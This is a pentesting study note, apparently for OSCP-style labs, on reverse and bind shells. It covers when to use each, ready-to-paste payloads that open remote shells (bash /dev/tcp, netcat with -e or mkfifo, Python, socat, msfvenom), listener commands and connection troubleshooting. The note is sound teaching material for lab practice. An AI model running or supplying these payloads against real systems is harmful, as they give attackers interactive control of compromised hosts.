---
tags: [methodology]
---
# Reverse and Bind Shells

> How code execution becomes an interactive shell — and which direction to open the connection.
> Related: [[Foothold MOC]] · [[Shell Upgrade and TTY]] · [[Reverse Shell Cheatsheet]] · [[File Transfers]] · [[Port Forwarding and Tunneling]]

## Reverse vs bind — the core difference
- **Reverse shell** — the *target* connects *out* to you. You run a listener; the payload dials home. **Default
  choice** because outbound is usually allowed even when inbound is firewalled.
- **Bind shell** — the *target* listens on a port with a shell attached; *you* connect *in*. Works only when the
  target's inbound port is reachable from you. Use it when outbound from the target is blocked but inbound isn't,
  when you can't run a listener, or when reaching an internal host through a tunnel is easier than routing a
  reverse connection back out.

```
REVERSE:  attacker (nc -lvnp 443)  ◄──────connect──────  target (payload dials out)
BIND:     attacker (nc target 4444)  ──────connect──────►  target (nc -lvnp 4444 -e /bin/sh)
```
The mnemonic: **whoever runs `-e` (attaches the shell) is the one that gets owned.** In reverse it's your
listener catching a shell the target attached to an *outbound* socket; in bind the target attaches a shell to a
*listening* socket and you dial in.

## Which one to use — decision matrix
| Target outbound | Target inbound (to your reach) | Use |
|---|---|---|
| Allowed | anything | **Reverse** (default — 443/80/53) |
| Blocked (egress filtered) | Allowed on some port | **Bind** |
| Blocked | Blocked | Pivot, or try DNS/ICMP/allowed-port tricks (rare on OSCP) |
| Deep internal host, no route back to you | You can reach it via a tunnel | **Bind** on the host + local forward is often simplest → [[Port Forwarding and Tunneling]] |

Key signal for **bind**: your reverse shell never connects back even though the payload clearly ran (webshell
returns, no errors) → egress is filtered. Stop retrying ports blindly and try a bind shell instead.

---

# Reverse shells

## The reverse-shell workflow (memorise this rhythm)
1. **Pick LHOST/LPORT.** `LHOST` = your VPN IP (`ip a` → `tun0`). `LPORT` = 443 or 80 (commonly allowed
   outbound). Set `export LHOST=10.10.14.5 LPORT=443`.
2. **Start the listener first**: `nc -lvnp 443` (or `rlwrap nc -lvnp 443` for arrow-key history, or pwncat).
3. **Deliver the payload** via your code-exec vector (webshell, command injection, exploit).
4. **Catch** the connection, then **immediately** stabilise. → [[Shell Upgrade and TTY]]

## Choosing a payload (match it to the target)
Whatever interpreters exist on the box. Full copy-paste list → [[Reverse Shell Cheatsheet]]. The essentials:

**Linux — bash (most common):**
```bash
bash -i >& /dev/tcp/LHOST/443 0>&1
bash -c 'bash -i >& /dev/tcp/LHOST/443 0>&1'    # wrap for a web param
```
**Any Unix with nc:**
```bash
nc LHOST 443 -e /bin/bash                        # if -e supported
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc LHOST 443 >/tmp/f   # if not
```
**Python (everywhere):**
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("LHOST",443));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh","-i"])'
```
**Windows — PowerShell** (base64 it to survive quoting): `powershell -e <base64>` — see [[Reverse Shell Cheatsheet]].

## Better listeners
- **`rlwrap nc -lvnp 443`** — arrow keys / history in the caught shell.
- **`pwncat-cs -lp 443`** — auto-stabilises the PTY, has upload/download built in. Great quality of life.
- **`nc -lvnp 443`** — always available, the baseline.

## Common reverse-shell failures  #rabbit-hole
- **Wrong LHOST** — using your NAT IP instead of the `tun0` VPN IP. The shell dials a place it can't reach.
- **Firewalled LPORT** — try 443/80/53; some boxes only allow those outbound. Confirm the target reaches you at
  all: `sudo tcpdump -i tun0 tcp port 443` and watch for the inbound SYN when the payload fires.
- **Bad quoting/encoding** in a web param — URL-encode `&`, `>`, spaces; wrap in `bash -c '...'`.
- **No `bash`/`python`** on the target — fall back to `nc`, `perl`, `php`, `mkfifo`. → [[Reverse Shell Cheatsheet]]
- **Shell dies on Ctrl-C** — you didn't stabilise. → [[Shell Upgrade and TTY]]
- **Payload ran but nothing connects back** — egress is likely filtered. Switch to a **bind shell** (below).

---

# Bind shells

## The bind-shell workflow
1. **Pick a BIND port on the target** — one you can reach. High ports (4444, 9001) work only if the host/network
   firewall permits inbound to them. If only specific ports are allowed inbound, bind to one of *those*.
2. **Deliver a payload** that makes the target **listen** with a shell attached. There is **no LHOST** — the
   target dials nowhere; you only set the listen port (call it `RPORT`).
3. **Connect in** from Kali: `nc -nv TARGET RPORT`.
4. **Stabilise** exactly as for a reverse shell. → [[Shell Upgrade and TTY]]

Set once: `export RHOST=10.10.10.20 RPORT=4444`.

## Bind payloads by platform
Full copy-paste list → [[Reverse Shell Cheatsheet]] (Bind shells section). The essentials:

**Linux — netcat:**
```bash
nc -lvnp 4444 -e /bin/bash                        # if this nc supports -e
# no -e (OpenBSD/GNU nc) — mkfifo bind:
rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc -lvnp 4444 > /tmp/f
```
**Linux — socat (drops a clean PTY, no stty needed):**
```bash
# target:
socat TCP-LISTEN:4444,reuseaddr,fork EXEC:'/bin/bash -li',pty,stderr,setsid,sigint,sane
# you connect with socat too (below) for the full terminal
```
**Linux — python (portable, self-stabilising):**
```bash
python3 -c 'import socket,os,pty;s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);s.bind(("0.0.0.0",4444));s.listen(1);c,_=s.accept();[os.dup2(c.fileno(),f) for f in(0,1,2)];pty.spawn("/bin/bash")'
```
**Windows — nc.exe (transfer it first → [[File Transfers]]):**
```cmd
nc.exe -lvnp 4444 -e cmd.exe
```
**msfvenom bind binaries — note LPORT is the *listen* port, no LHOST:**
```bash
msfvenom -p linux/x64/shell_bind_tcp   LPORT=4444 -f elf -o bind        # stageless → plain nc connects
msfvenom -p windows/x64/shell_bind_tcp LPORT=4444 -f exe -o bind.exe
```
Use the **stageless** `shell_bind_tcp` (not `meterpreter/bind_tcp`) so a plain `nc` can connect without the MSF
handler. → [[Public Exploit Research]]

## Connecting in
```bash
nc -nv $RHOST $RPORT                               # plain
rlwrap nc -nv $RHOST $RPORT                         # arrow keys / history
ncat --ssl $RHOST $RPORT                            # only if bound with ncat --ssl
socat FILE:`tty`,raw,echo=0 TCP:$RHOST:$RPORT       # full PTY, matches the socat bind above
```

## Bind shells + pivoting (the localhost trap and the deep-host case)
- A payload that binds to **`127.0.0.1:4444`** instead of `0.0.0.0` is only reachable *on the box itself*. You
  can't `nc` it from Kali — you must **port-forward** to it (e.g. `ssh -L 4444:127.0.0.1:4444 user@target`, or
  chisel). → [[Port Forwarding and Tunneling]]
- For a **deep internal host** that has no route back to you, a bind shell you reach *through* an existing tunnel
  is often cleaner than trying to route a reverse connection out through multiple hops. Forward a local port to
  the internal host's bind port and connect to your own localhost. → [[Proxychains and SOCKS]]

## Bind-shell troubleshooting  #rabbit-hole
The whole game is reading *how* the connection fails. Probe with `nmap -Pn -p RPORT --reason RHOST` or
`nc -nvz RHOST RPORT` and interpret:

- **`Connection refused` / RST (nmap reason `reset`)** → the port is reachable but **nothing is listening**. The
  payload didn't run, crashed, or bound to a different port/interface. Re-check the payload actually executed;
  confirm on the target with `ss -tlnp | grep RPORT` if you have any exec channel.
- **Connection **hangs / times out** (nmap `no-response`, state `filtered`)** → a **firewall is dropping your
  inbound** to that port. This is the #1 bind-shell killer. Bind to a port that's actually allowed inbound, or
  give up on bind and go **reverse / pivot**. Proof it's the firewall and not a dead payload: if the target can
  `nc localhost RPORT` fine but you time out, ingress is filtered.
- **`bind: Address already in use`** → the port is taken (another service, or a previous payload still holding
  it). Pick a different port, or add address reuse: socat `reuseaddr`, python `SO_REUSEADDR`, and kill the stale
  process.
- **`nc: invalid option -- 'e'`** → the target's netcat has no `-e`. Use the **mkfifo** variant, or socat/python.
- **Connects then instantly drops** → the shell process died (wrong shell path, e.g. no `/bin/bash` — try
  `/bin/sh`), or `-e` spawned something that exited. Test with `/bin/sh`.
- **Bound to `127.0.0.1`** → unreachable from Kali by design. Port-forward to it. → [[Port Forwarding and Tunneling]]
- **Reachable but dumb/unstable shell** → stabilise like any shell; the socat-PTY bind avoids this entirely. →
  [[Shell Upgrade and TTY]]
- **Windows host firewall** silently drops inbound — even with `nc.exe` listening it'll time out. Reverse is
  almost always easier on Windows; if you must bind, open the firewall (`netsh advfirewall`) only if you already
  have the privilege to do so.

### refused vs filtered — the one distinction to internalise
```
RST  (refused)  = you reached the host, nothing is listening   → fix the PAYLOAD
timeout (drop)  = a firewall ate your packet                   → fix the ROUTE (allowed port / reverse / pivot)
```
